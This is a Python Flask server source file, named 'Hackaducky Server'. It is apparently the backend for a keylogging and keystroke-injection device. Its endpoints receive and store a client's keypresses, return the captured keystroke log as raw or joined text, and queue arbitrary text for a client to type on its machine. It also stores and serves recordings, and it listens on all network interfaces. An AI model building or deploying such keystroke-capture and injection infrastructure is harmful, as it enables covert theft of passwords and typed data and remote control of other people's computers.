#MAKEE A TERMINAL COMMAND THING

from flask import Flask, request
import os
import signal

log = []
recording = []
PID = os.getpid()


time = "10"
totype = "shrey is super cool"

app = Flask(__name__)
@app.route('/log', methods=['POST'])
def log_keypress():
    data = request.json
    print(f"Key pressed: {data['key']}")
    if data['key'] is not None:
        log.append(data['key'])
    return {'status': 'success'}

@app.route('/')
def spew():
    return "Hackaducky Server is running!"

@app.route('/forcetype', methods=['POST'])
def forcetype():
    global totype
    data = request.json
    totype = data.get('text', '')
    try:
        data.get('time', '')
        time = data.get('time', '')
    except:
        time = ""
    return {'status': 'success'}
    
@app.route('/type', methods=['GET'])
def type_text():
    global totype, time
    if totype:
        print(f"Typing: {totype} at {time}")
        # Here you would implement the typing logic, e.g., using pynput
        # For now, we just return the text
        return {'text': totype, 'time': time}
    else:
        return {'text': '', 'time': ''}

@app.route('/return', methods=['POST'])
def return_log():
    return {'log': log}

@app.route('/clear', methods=['POST'])
def clear_log():
    global log
    log = []
    return {'status': 'log cleared'}

@app.route('/cleanshow', methods=['GET'])
def cleanshow():
    temp = log.copy()
    stringy = ''.join(temp)
    print(stringy)
    return {'log': stringy}

@app.route('/shutdown', methods=['POST'])
def shutdown():
    print("Shutting down server...")
    pid = os.getpid()
    assert pid == PID
    os.kill(pid, signal.SIGINT)
    return "OK", 200

@app.route('/record', methods=['POST'])
def record():
    data = request.json
    global recording
    recording = data.get('recording', [])
    print(f"Recording received: {recording}")
    return {'status': 'recording sent'}

@app.route('/getrecording', methods=['GET'])
def get_recording():
    global recording
    return {'recording': recording}

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=5050)